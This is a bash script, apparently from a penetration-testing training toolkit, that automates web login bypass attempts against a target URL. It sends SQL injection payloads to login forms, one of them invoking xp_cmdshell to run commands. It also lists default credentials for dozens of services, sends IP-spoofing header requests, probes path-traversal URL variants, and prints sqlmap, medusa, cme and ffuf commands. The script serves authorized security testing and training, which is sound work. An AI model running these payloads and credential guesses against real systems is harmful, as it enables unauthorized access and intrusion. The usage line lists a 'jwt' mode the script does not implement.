#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Web Authentication Bypass Reference
#
# Usage:
#   ./auth_bypass.sh [URL] [MODE]
#
# Modes: sqli | default | jwt | headers | path | all
#
# Example:
#   ./auth_bypass.sh "http://10.10.10.10/login" all
#   ./auth_bypass.sh "http://10.10.10.10/admin" headers
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_URL="${1:-}"
MODE="${2:-all}"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║         WEB AUTH BYPASS REFERENCE & TESTER             ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
[[ -n "$TARGET_URL" ]] && echo "Target : $TARGET_URL"
echo "Mode   : $MODE"
echo

# ─────────────────────────────────────────────
# Quick test helper
# ─────────────────────────────────────────────
try_bypass() {
    local desc="$1" url="${2:-$TARGET_URL}" method="${3:-GET}" data="${4:-}" headers="${5:-}"

    [[ -z "$url" ]] && return

    local CURL_ARGS=(-sk --max-time 8 -o /dev/null -w "%{http_code}")
    [[ "$method" == "POST" ]] && CURL_ARGS+=(-X POST)
    [[ -n "$data" ]] && CURL_ARGS+=(-d "$data")
    [[ -n "$headers" ]] && {
        while IFS= read -r h; do
            CURL_ARGS+=(-H "$h")
        done <<< "$headers"
    }

    CODE=$(curl "${CURL_ARGS[@]}" "$url" 2>/dev/null)
    [[ "$CODE" == "200" || "$CODE" == "302" ]] && hit "HTTP $CODE — $desc" || \
        echo "  [HTTP $CODE] $desc"
}

# ─────────────────────────────────────────────
# SQL Injection Authentication Bypass
# ─────────────────────────────────────────────
show_sqli_bypass() {
    label "SQL INJECTION AUTH BYPASS"
    info "Classic SQL injection payloads for login forms:"
    echo
    declare -a SQLI_PAYLOADS=(
        "admin'--"
        "admin' #"
        "admin'/*"
        "' OR 1=1--"
        "' OR 1=1#"
        "' OR '1'='1'--"
        "') OR ('1'='1"
        "admin' OR '1'='1"
        "1' OR '1'='1' AND '1'='1"
        "admin'/**/OR/**/1=1--"
        "'; EXEC xp_cmdshell('whoami')--"
        '"; SELECT * FROM users--'
        "admin\" OR \"1\"=\"1"
        "\" OR 1=1--"
    )

    for payload in "${SQLI_PAYLOADS[@]}"; do
        echo "  username=$payload | password=anything"
        if [[ -n "$TARGET_URL" ]]; then
            try_bypass "SQLi: $payload" "$TARGET_URL" "POST" \
                "username=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))" 2>/dev/null || echo "$payload")&password=x"
        fi
    done

    echo
    echo -e "${GREEN}Test with curl:${NC}"
    echo "  curl -X POST '$TARGET_URL' -d \"user=' OR 1=1--&pass=x\" -L"
    echo "  sqlmap -u '$TARGET_URL' --forms --dbs --batch"
}

# ─────────────────────────────────────────────
# Default Credentials
# ─────────────────────────────────────────────
show_default_creds() {
    label "DEFAULT CREDENTIALS (By Service)"

    declare -A DEFAULTS
    DEFAULTS["Apache Tomcat"]="admin:admin | tomcat:tomcat | admin:s3cret | manager:manager"
    DEFAULTS["Jenkins"]="admin:admin | admin:password | jenkins:jenkins"
    DEFAULTS["Webmin"]="admin:admin | root:root | webmin:webmin"
    DEFAULTS["phpMyAdmin"]="root:(empty) | admin:admin | pma:pma"
    DEFAULTS["Grafana"]="admin:admin"
    DEFAULTS["Kibana"]="elastic:changeme | admin:admin"
    DEFAULTS["MongoDB Express"]="admin:pass"
    DEFAULTS["Splunk"]="admin:changeme"
    DEFAULTS["Nagios"]="nagiosadmin:nagios"
    DEFAULTS["GitLab"]="root:5iveL!fe | root:password | root:gitlab_admin"
    DEFAULTS["WordPress"]="admin:admin | admin:password | admin:wordpress"
    DEFAULTS["Joomla"]="admin:admin | administrator:admin"
    DEFAULTS["Drupal"]="admin:admin"
    DEFAULTS["SonarQube"]="admin:admin"
    DEFAULTS["Portainer"]="admin:admin | admin:portainer"
    DEFAULTS["RabbitMQ"]="guest:guest"
    DEFAULTS["ActiveMQ"]="admin:admin"
    DEFAULTS["Jupyter"]="(no auth by default)"
    DEFAULTS["Elasticsearch"]="elastic:changeme (old versions: no auth)"
    DEFAULTS["RouterOS/MikroTik"]="admin:(empty)"
    DEFAULTS["Cisco ASA"]="cisco:cisco | admin:Admin"
    DEFAULTS["VMware vCenter"]="administrator@vsphere.local:VMware1!"
    DEFAULTS["FTP"]="anonymous:(any email) | ftp:ftp | admin:admin"
    DEFAULTS["SSH"]="root:root | root:toor | admin:admin | pi:raspberry"
    DEFAULTS["MSSQL"]="sa:sa | sa:(empty) | sa:password | sa:Password1"
    DEFAULTS["MySQL"]="root:(empty) | root:root | mysql:mysql"
    DEFAULTS["OracleDB"]="sys:change_on_install | system:manager | dbsnmp:dbsnmp"

    for SERVICE in "${!DEFAULTS[@]}"; do
        echo -e "  ${GREEN}$SERVICE${NC}: ${DEFAULTS[$SERVICE]}"
    done

    echo
    info "Automated default cred testing:"
    echo "  # cme with default list:"
    echo "  cme smb $TARGET_URL -u admin -p admin administrator password"
    echo "  # medusa:"
    echo "  medusa -h TARGET -u admin -P /usr/share/wordlists/metasploit/unix_passwords.txt -M http -m DIR:/login"
}

# ─────────────────────────────────────────────
# HTTP Header-Based Auth Bypass
# ─────────────────────────────────────────────
show_header_bypass() {
    label "HTTP HEADER AUTH BYPASS"

    info "Try these headers to bypass IP restrictions and auth:"
    echo
    echo -e "${GREEN}[X-Forwarded-For / IP Spoofing]:${NC}"
    BYPASS_HEADERS=(
        "X-Forwarded-For: 127.0.0.1"
        "X-Forwarded-For: localhost"
        "X-Forwarded-For: 192.168.0.1"
        "X-Real-IP: 127.0.0.1"
        "X-Originating-IP: 127.0.0.1"
        "X-Remote-IP: 127.0.0.1"
        "X-Client-IP: 127.0.0.1"
        "Client-IP: 127.0.0.1"
        "True-Client-IP: 127.0.0.1"
    )
    for h in "${BYPASS_HEADERS[@]}"; do
        echo "  curl -H '$h' '$TARGET_URL'"
        [[ -n "$TARGET_URL" ]] && try_bypass "Header: $h" "$TARGET_URL" "GET" "" "$h"
    done

    echo
    echo -e "${GREEN}[Host Header Injection]:${NC}"
    echo "  curl -H 'Host: admin.target.com' '$TARGET_URL'"
    echo "  curl -H 'Host: localhost' '$TARGET_URL'"
    echo
    echo -e "${GREEN}[HTTP Method Override]:${NC}"
    echo "  curl -X POST -H 'X-HTTP-Method-Override: GET' '$TARGET_URL'"
    echo "  curl -X POST -H 'X-Method-Override: GET' '$TARGET_URL'"
    echo
    echo -e "${GREEN}[Referer Bypass]:${NC}"
    echo "  curl -H 'Referer: http://localhost/admin' '$TARGET_URL'"
    echo "  curl -H 'Referer: $TARGET_URL' '$TARGET_URL/admin'"
    echo
    echo -e "${GREEN}[User-Agent Bypass]:${NC}"
    echo "  curl -A 'Googlebot/2.1' '$TARGET_URL'"
    echo "  curl -A 'Mozilla/5.0 (Internal)' '$TARGET_URL'"
}

# ─────────────────────────────────────────────
# Path Traversal Auth Bypass
# ─────────────────────────────────────────────
show_path_bypass() {
    label "URL PATH BYPASS TECHNIQUES"

    [[ -n "$TARGET_URL" ]] && {
        BASE_URL=$(echo "$TARGET_URL" | sed 's|/[^/]*$||')
        PROTECTED=$(echo "$TARGET_URL" | grep -oP '[^/]+$' | head -n1)
    } || {
        BASE_URL="http://TARGET"
        PROTECTED="admin"
    }

    PATHS=(
        "/$PROTECTED/"
        "/$PROTECTED%2f"
        "/$PROTECTED%252f"
        "/$PROTECTED/."
        "/./admin"
        "/%2e/$PROTECTED"
        "/$PROTECTED..;/"
        "/;/$PROTECTED"
        "/admin/..%2F"
        "/$PROTECTED#"
        "/$PROTECTED?"
        "/NONEXISTENT/../$PROTECTED"
        "/api/../$PROTECTED"
        "/v1/../$PROTECTED"
        "/static/../../$PROTECTED"
    )

    for path in "${PATHS[@]}"; do
        URL="${BASE_URL}${path}"
        CODE=$(curl -sk -o /dev/null -w "%{http_code}" "$URL" 2>/dev/null)
        [[ "$CODE" == "200" ]] && hit "HTTP 200 — Path bypass: $path" || \
            printf "  [HTTP %s] %s\n" "$CODE" "$path"
    done

    echo
    echo -e "${GREEN}ffuf path bypass:${NC}"
    echo "  ffuf -u '${BASE_URL}/FUZZ' -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -fc 403"
}

# ─────────────────────────────────────────────
# Dispatch
# ─────────────────────────────────────────────
case "${MODE,,}" in
    sqli)     show_sqli_bypass ;;
    default)  show_default_creds ;;
    headers)  show_header_bypass ;;
    path)     show_path_bypass ;;
    all)
        show_sqli_bypass
        show_default_creds
        show_header_bypass
        show_path_bypass
        ;;
    *)
        echo "Usage: $0 [URL] [sqli|default|headers|path|all]"
        exit 1
        ;;
esac

echo
ok "Auth bypass reference complete."
